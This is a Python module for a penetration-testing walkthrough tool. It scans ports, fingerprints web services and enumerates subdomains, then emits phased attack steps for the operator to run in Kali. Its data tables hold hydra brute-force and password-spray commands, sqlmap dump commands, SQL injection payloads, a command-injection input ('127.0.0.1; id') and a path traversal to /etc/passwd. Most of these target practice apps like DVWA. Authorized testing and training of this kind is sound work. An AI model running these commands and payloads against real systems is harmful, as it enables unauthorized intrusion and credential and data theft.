"""
Target-driven GUIDED methodology engine.

Given a target, it runs BENIGN enumeration (TCP connect scan, banner grab,
HTTP fingerprint), then builds a step-by-step WALKTHROUGH organised by the
standard methodology phases:

    1. Scan & Discover   2. Identify Services   3. Enumerate
    4. Find Vulnerabilities   5. Exploit

For each phase it lists concrete steps — what to RUN and what to LOOK FOR —
mapped to ATT&CK techniques. It NEVER runs exploits; it scans, fingerprints,
and GUIDES. The operator runs the commands by hand in Kali. Pure-Python, no
nmap dependency. Bind every run to an authorized engagement (endpoint does)
and only target in-scope hosts.
"""
from __future__ import annotations

import re
import socket
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse

import httpx

COMMON_PORTS = {
    21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns", 80: "http",
    110: "pop3", 111: "rpcbind", 135: "msrpc", 139: "netbios", 143: "imap",
    443: "https", 445: "smb", 1433: "mssql", 1521: "oracle", 3306: "mysql",
    3389: "rdp", 5432: "postgres", 5900: "vnc", 6379: "redis", 8080: "http",
    8081: "http", 8082: "http", 8083: "http", 8084: "http", 8085: "http",
    8443: "https", 9200: "http", 27017: "mongodb",
}
HTTP_PORTS = {80, 443, 8080, 8081, 8082, 8083, 8084, 8085, 8443, 9200}

APP_SIGS = [
    ("VulnLab", r"VulnLab|Practice Target"),
    ("DVWA", r"Damn Vulnerable Web App"),
    ("OWASP Juice Shop", r"OWASP Juice Shop|juice-shop"),
    ("bWAPP", r"bWAPP|bee-box"),
    ("WebGoat", r"WebGoat"),
    ("Mutillidae", r"Mutillidae|NOWASP"),
    ("phpMyAdmin", r"phpMyAdmin"),
    ("WordPress", r"wp-content|WordPress"),
    ("Apache Tomcat", r"Apache Tomcat"),
]

TECH_SIGS = [
    ("WordPress", r"wp-content|wp-includes|/wp-json"),
    ("Drupal", r"Drupal|/sites/default/|drupal\.js"),
    ("Joomla", r"Joomla|/media/jui/"),
    ("Magento", r"Magento|/skin/frontend/"),
    ("Laravel", r"laravel_session|XSRF-TOKEN"),
    ("Django", r"csrftoken|__admin__|Django"),
    ("Ruby on Rails", r"_rails|X-Runtime"),
    ("React", r"data-reactroot|__REACT_DEVTOOLS|/static/js/main"),
    ("Angular", r"ng-version|angular"),
    ("Vue.js", r"data-v-[0-9a-f]{8}|vue(\.runtime)?\.js"),
    ("Next.js", r"/_next/|__NEXT_DATA__"),
    ("jQuery", r"jquery[.-]"),
    ("Bootstrap", r"bootstrap(\.min)?\.(css|js)"),
    ("PHP", r"PHPSESSID|\.php\b"),
    ("ASP.NET", r"ASP\.NET|__VIEWSTATE|ASPXAUTH"),
    ("nginx", r"\bnginx\b"),
    ("Apache", r"\bApache\b"),
    ("Microsoft-IIS", r"Microsoft-IIS"),
]

WAF_SIGS = [
    ("Cloudflare", r"cloudflare|__cfduid|cf-ray"),
    ("Akamai", r"akamai|AkamaiGHost"),
    ("AWS WAF / ELB", r"awselb|x-amzn|x-amz-cf"),
    ("Sucuri", r"sucuri|x-sucuri"),
    ("Imperva Incapsula", r"incap_ses|visid_incap|imperva"),
    ("F5 BIG-IP", r"BigIP|BIGipServer|F5"),
    ("ModSecurity", r"mod_security|modsecurity"),
    ("Barracuda", r"barra_counter|barracuda"),
]

SECURITY_HEADERS = [
    "strict-transport-security", "content-security-policy", "x-frame-options",
    "x-content-type-options", "referrer-policy", "permissions-policy",
]

INTERESTING_PATHS = [
    "/robots.txt", "/sitemap.xml", "/.git/config", "/.env",
    "/.well-known/security.txt", "/server-status", "/phpinfo.php",
    "/.htaccess", "/backup.zip", "/admin/", "/wp-login.php",
]

COMMON_SUBS = [
    "www", "mail", "ftp", "api", "dev", "staging", "test", "admin", "portal",
    "vpn", "remote", "blog", "shop", "store", "app", "m", "mobile", "secure",
    "login", "dashboard", "cpanel", "webmail", "ns1", "ns2", "smtp", "git",
]

LAB_TARGETS = [
    {"name": "VulnLab (runs on Windows)", "port": 5000, "app": "VulnLab",
     "desc": "Built-in SQLi practice target — run  python labs/vuln_target.py  (no Docker/Kali needed)"},
    {"name": "DVWA", "port": 8081, "app": "DVWA",
     "desc": "Damn Vulnerable Web App — SQLi, XSS, command injection, LFI, brute force"},
    {"name": "OWASP Juice Shop", "port": 8082, "app": "juiceshop",
     "desc": "Modern vulnerable web app — SQLi, broken auth, XSS"},
    {"name": "bWAPP", "port": 8083, "app": "bwapp",
     "desc": "100+ web vulnerabilities (install /install.php first)"},
    {"name": "WebGoat", "port": 8084, "app": "webgoat",
     "desc": "OWASP guided lessons (path /WebGoat)"},
    {"name": "Mutillidae II", "port": 8085, "app": "mutillidae",
     "desc": "OWASP Top 10 playground"},
]

# the methodology phases, in order
PHASES = [
    {"id": "scan", "name": "1. Scan & Discover", "goal": "Find open ports and running services"},
    {"id": "identify", "name": "2. Identify Services", "goal": "Determine what each service is — version and app"},
    {"id": "enumerate", "name": "3. Enumerate", "goal": "Dig into each service for content, users, and config"},
    {"id": "vulns", "name": "4. Find Vulnerabilities", "goal": "Match findings to known weaknesses and default creds"},
    {"id": "exploit", "name": "5. Exploit", "goal": "Exploit a confirmed weakness — run in Kali, then log it"},
]

# per-service steps:  (phase, technique_id, title, tool, command, look_for)
SERVICE_STEPS = {
    "http": [
        ("enumerate", "T1083", "Directory & file discovery", "gobuster",
         "gobuster dir -u {url} -w /usr/share/wordlists/dirb/common.txt",
         "Hidden pages — /admin, /login, backups, config, .git"),
        ("enumerate", "T1595", "Web server vulnerability scan", "nikto",
         "nikto -h {url}", "Outdated software, misconfigs, dangerous files"),
        ("vulns", "T1190", "Search known exploits", "searchsploit",
         "searchsploit <server> <version>", "Public exploits for the detected server/app version"),
        ("exploit", "T1190", "SQL injection test", "sqlmap",
         "sqlmap -u \"{url}?id=1\" --batch --dbs", "An injectable parameter -> dump the database"),
    ],
    "ssh": [
        ("enumerate", "T1046", "SSH configuration audit", "ssh-audit",
         "ssh-audit {host}", "Weak algorithms, exact version"),
        ("vulns", "T1110", "Search SSH exploits", "searchsploit",
         "searchsploit openssh", "Public exploits for the OpenSSH version"),
        ("exploit", "T1110", "Password brute force", "hydra",
         "hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://{host}", "Valid SSH credentials"),
    ],
    "ftp": [
        ("enumerate", "T1078", "Try anonymous login", "ftp",
         "ftp {host}    # user: anonymous", "Anonymous access to files"),
        ("vulns", "T1190", "Search FTP exploits", "searchsploit",
         "searchsploit vsftpd", "Known vulns — e.g. vsftpd 2.3.4 backdoor"),
        ("exploit", "T1110", "FTP brute force", "hydra",
         "hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://{host}", "Valid FTP credentials"),
    ],
    "smb": [
        ("enumerate", "T1135", "Enumerate SMB shares & users", "enum4linux",
         "enum4linux -a {host}", "Open shares, user list, OS info"),
        ("vulns", "T1210", "Check SMB vulnerabilities", "nmap",
         "nmap --script smb-vuln* -p445 {host}", "EternalBlue (MS17-010) and similar"),
        ("exploit", "T1110", "Credential spray", "netexec",
         "netexec smb {host} -u users.txt -p pass.txt", "Valid creds / share access"),
    ],
    "mysql": [
        ("vulns", "T1110", "MySQL brute force", "hydra",
         "hydra -l root -P pass.txt mysql://{host}", "Valid database credentials"),
    ],
    "redis": [
        ("exploit", "T1190", "Unauthenticated Redis access", "redis-cli",
         "redis-cli -h {host} ping", "No-auth access -> often leads to RCE"),
    ],
    "telnet": [
        ("exploit", "T1110", "Telnet brute force", "hydra",
         "hydra -l admin -P pass.txt telnet://{host}", "Valid credentials"),
    ],
    "rdp": [
        ("exploit", "T1110", "RDP brute force", "hydra",
         "hydra -l admin -P pass.txt rdp://{host}", "Valid RDP credentials"),
    ],
}

# detected-app steps (usually exploit-phase, often browser-based)
APP_STEPS = {
    "VulnLab": [
        ("exploit", "T1190", "SQL injection (dump all users)", "browser",
         "Open {url}search?id=1' OR '1'='1   (User ID box)", "Returns EVERY user = SQLi confirmed"),
        ("exploit", "T1190", "SQL injection (dump password hashes)", "browser",
         "User ID:  1' UNION SELECT id,user,password,role FROM users-- -", "Username + MD5 password hash for each user"),
    ],
    "DVWA": [
        ("exploit", "T1190", "SQL injection (DVWA SQLi page)", "browser",
         "DVWA -> SQL Injection -> User ID:  1' OR '1'='1", "Dumps all users = SQLi confirmed"),
        ("exploit", "T1059", "Command injection (DVWA)", "browser",
         "DVWA -> Command Injection -> Ping:  127.0.0.1; id", "Command output = remote code execution"),
        ("exploit", "T1083", "Local file inclusion (DVWA)", "browser",
         "DVWA -> File Inclusion -> ?page=../../../../etc/passwd", "Reads system files off the server"),
        ("exploit", "T1110", "Login brute force (DVWA)", "hydra",
         "hydra {host} http-post-form \"/login.php:username=^USER^&password=^PASS^:Login failed\" -l admin -P rockyou.txt",
         "Valid login credentials"),
    ],
    "OWASP Juice Shop": [
        ("exploit", "T1190", "SQLi auth bypass (login)", "browser",
         "Login -> Email:  ' OR 1=1--", "Logs you in as the first user (admin)"),
        ("enumerate", "T1083", "Find the score-board", "browser",
         "Visit /#/score-board", "The hidden challenge board"),
    ],
    "WordPress": [
        ("enumerate", "T1595", "WordPress enumeration", "wpscan",
         "wpscan --url {url} --enumerate u,vp", "Users, vulnerable plugins/themes"),
    ],
}


def lab_targets() -> list[dict]:
    return LAB_TARGETS


def parse_target(target: str):
    target = (target or "").strip()
    if not target:
        return None, None
    if "://" in target:
        u = urlparse(target)
        return u.hostname, u.port
    if target.count(":") == 1:
        host, _, p = target.partition(":")
        try:
            return host, int(p)
        except ValueError:
            return host, None
    return target, None


def _check(host: str, port: int, timeout: float):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        return port if s.connect_ex((host, port)) == 0 else None
    except Exception:
        return None
    finally:
        s.close()


def scan_ports(host: str, ports, timeout: float = 0.7) -> list[int]:
    found = []
    with ThreadPoolExecutor(max_workers=40) as ex:
        for r in ex.map(lambda p: _check(host, p, timeout), ports):
            if r:
                found.append(r)
    return sorted(found)


def grab_banner(host: str, port: int, timeout: float = 1.2) -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        try:
            s.sendall(b"\r\n")
        except Exception:
            pass
        data = s.recv(256)
        s.close()
        return data.decode("utf-8", "ignore").strip()[:120]
    except Exception:
        return ""


def http_fingerprint(host: str, port: int) -> dict | None:
    scheme = "https" if port in (443, 8443) else "http"
    url = f"{scheme}://{host}:{port}/"
    try:
        with httpx.Client(timeout=6, verify=False, follow_redirects=True) as c:
            r = c.get(url)
    except Exception:
        return None
    body = r.text[:25000] if r.text else ""
    title = ""
    m = re.search(r"<title[^>]*>(.*?)</title>", body, re.I | re.S)
    if m:
        title = re.sub(r"\s+", " ", m.group(1)).strip()[:90]
    app = ""
    hay = body + " " + str(dict(r.headers))
    for name, pat in APP_SIGS:
        if re.search(pat, hay, re.I):
            app = name
            break
    return {"url": str(r.url), "status": r.status_code,
            "server": r.headers.get("server", ""), "title": title, "app": app}


def _is_ip(host: str) -> bool:
    try:
        socket.inet_aton(host)
        return True
    except OSError:
        return False


def web_recon(host: str, port: int) -> dict:
    """Real-website read-only recon: tech stack, WAF, security headers,
    interesting files. All benign HTTP GETs."""
    scheme = "https" if port in (443, 8443) else "http"
    base = f"{scheme}://{host}:{port}"
    out = {"tech": [], "waf": "", "headers_missing": [], "files": []}
    try:
        with httpx.Client(timeout=6, verify=False, follow_redirects=True) as c:
            r = c.get(base + "/")
            hay = (r.text[:30000] if r.text else "") + " " + str(dict(r.headers)) + " " + str(r.cookies)
            for name, pat in TECH_SIGS:
                if re.search(pat, hay, re.I) and name not in out["tech"]:
                    out["tech"].append(name)
            for name, pat in WAF_SIGS:
                if re.search(pat, hay, re.I):
                    out["waf"] = name
                    break
            present = {k.lower() for k in r.headers}
            out["headers_missing"] = [h for h in SECURITY_HEADERS if h not in present]

            # SPA / catch-all canary: many sites (React/Vue/etc.) return the app
            # shell (200) for EVERY path. Hit a nonsense path first; if it's 200,
            # the site is catch-all and a 200 on /backup.zip means nothing.
            spa = False
            canary_len = -1
            try:
                cn = c.get(base + "/zzz-vl-canary-9182-not-real")
                if cn.status_code == 200 and cn.content:
                    spa = True
                    canary_len = len(cn.content)
            except Exception:
                pass
            out["spa"] = spa

            # interesting files — only flag a 200 that is NOT just the SPA shell
            for path in INTERESTING_PATHS:
                try:
                    fr = c.get(base + path)
                    if fr.status_code != 200 or not fr.content:
                        continue
                    if "<title>404" in fr.text[:300].lower():
                        continue
                    # if the site is catch-all and this looks like the shell, skip it
                    if spa and abs(len(fr.content) - canary_len) < 64:
                        continue
                    out["files"].append({"path": path, "status": fr.status_code, "len": len(fr.content)})
                except Exception:
                    pass
    except Exception:
        pass
    return out


def subdomain_enum(domain: str) -> list[str]:
    """Passive subdomain discovery via crt.sh (certificate transparency) plus a
    common-name DNS sweep. No API key. Benign."""
    found: set[str] = set()
    # crt.sh certificate transparency
    try:
        with httpx.Client(timeout=10) as c:
            r = c.get(f"https://crt.sh/?q=%25.{domain}&output=json")
            if r.status_code == 200:
                for row in r.json():
                    for nm in str(row.get("name_value", "")).splitlines():
                        nm = nm.strip().lstrip("*.").lower()
                        if nm.endswith(domain) and "@" not in nm:
                            found.add(nm)
    except Exception:
        pass
    # common-name DNS sweep
    def _resolve(sub):
        host = f"{sub}.{domain}"
        try:
            socket.gethostbyname(host)
            return host
        except Exception:
            return None
    with ThreadPoolExecutor(max_workers=30) as ex:
        for r in ex.map(_resolve, COMMON_SUBS):
            if r:
                found.add(r)
    return sorted(found)[:60]


def _fill(s: str, host: str, port: int, url: str) -> str:
    return (s or "").replace("{host}", host).replace("{port}", str(port)).replace("{url}", url)


def _step(phase, tid, title, tool, action, look_for, auto=False):
    return {"phase": phase, "technique_id": tid, "title": title, "tool": tool,
            "action": action, "look_for": look_for, "auto": auto}


def build_walkthrough(host: str, services: list[dict]) -> list[dict]:
    by_phase = {p["id"]: [] for p in PHASES}

    # Phase 1 — scan (already done)
    by_phase["scan"].append(_step(
        "scan", "T1046", "Port scan completed", "nmap",
        f"nmap -sV -p- {host}",
        f"{len(services)} open service(s) found — listed below" if services else "no open ports",
        auto=True))

    for s in services:
        port = s["port"]
        h = s.get("http")
        url = (h or {}).get("url") or f"http://{host}:{port}/"
        # Phase 2 — identify
        if h:
            label = (h.get("app") or "web server") + (f" — {h['server']}" if h.get("server") else "")
            by_phase["identify"].append(_step(
                "identify", "T1592", f"Port {port}: {label}", "http-fingerprint",
                f"whatweb {url}", "Confirm the app + version you'll target", auto=True))
        else:
            by_phase["identify"].append(_step(
                "identify", "T1592", f"Port {port}: {s['service']}", "banner",
                s.get("banner") or f"nc {host} {port}", "Identify the service and version", auto=True))

        # Phases 3-5 — service + app steps
        base = "http" if h else s["service"]
        for phase, tid, title, tool, cmd, look in SERVICE_STEPS.get(base, []):
            by_phase[phase].append(_step(phase, tid, title, tool, _fill(cmd, host, port, url), look))
        app = (h or {}).get("app")
        if app and app in APP_STEPS:
            for phase, tid, title, tool, cmd, look in APP_STEPS[app]:
                by_phase[phase].append(_step(phase, tid, title, tool, _fill(cmd, host, port, url), look))

    phases = []
    for p in PHASES:
        phases.append({**p, "steps": by_phase[p["id"]]})
    return phases


def run(target: str) -> dict:
    host, port = parse_target(target)
    if not host:
        return {"ok": False, "error": "could not parse target"}
    try:
        socket.gethostbyname(host)
    except Exception:
        return {"ok": False, "error": f"cannot resolve host '{host}'"}

    ports = [port] if port else sorted(COMMON_PORTS)
    open_ports = scan_ports(host, ports)

    services = []
    for p in open_ports:
        svc = COMMON_PORTS.get(p, "unknown")
        entry = {"port": p, "service": svc, "banner": "", "http": None}
        treat_http = False
        if p in HTTP_PORTS or svc in ("http", "https", "unknown"):
            fp = http_fingerprint(host, p)
            if fp:
                entry["http"] = fp
                treat_http = True
                if svc == "unknown":
                    entry["service"] = "http"
        if treat_http:
            entry["web"] = web_recon(host, p)
        else:
            entry["banner"] = grab_banner(host, p)
        services.append(entry)

    # subdomain enumeration only makes sense for a real domain (not an IP/localhost)
    subdomains = []
    if not _is_ip(host) and "." in host and host not in ("localhost",):
        subdomains = subdomain_enum(host)

    phases = build_walkthrough(host, services)
    step_count = sum(len(ph["steps"]) for ph in phases)
    return {
        "ok": True, "target": target, "host": host,
        "open_ports": open_ports, "services": services, "phases": phases,
        "subdomains": subdomains, "step_count": step_count,
        "note": "Benign recon only. The walkthrough guides you phase by phase — "
                "you run each command in Kali; nothing is executed here.",
    }
